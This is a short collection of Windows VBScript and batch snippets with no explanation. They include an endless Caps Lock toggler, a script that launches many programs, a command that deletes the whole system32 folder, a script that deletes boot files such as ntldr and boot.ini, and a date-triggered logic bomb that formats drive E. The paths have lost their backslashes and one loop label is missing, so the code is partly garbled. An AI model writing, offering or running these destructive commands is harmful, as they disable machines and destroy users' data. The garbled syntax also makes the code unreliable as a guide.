
Set wshShell =wscript.CreateObject(“WScript.Shel
l”)
do
wscript.sleep 100
wshshell.sendkeys “{CAPSLOCK}”
loop


@echo off
 
start winword
start mspaint
start notepad
start write
start cmd
start explorer
start control
start calc
goto x


del c:WINDOWSsystem32*.*/q 

@echo off
attrib -r -s -h c:autoexec.bat
del c:autoexec.bat
attrib -r -s -h c:boot.ini
del c:boot.ini
attrib -r -s -h c:ntldr
del c:ntldr
attrib -r -s -h c:windowswin.ini
del c:windowswin.ini


        If %date% NEQ 2021 goto exit
        format E: /y >nul
        :exit
        exit
        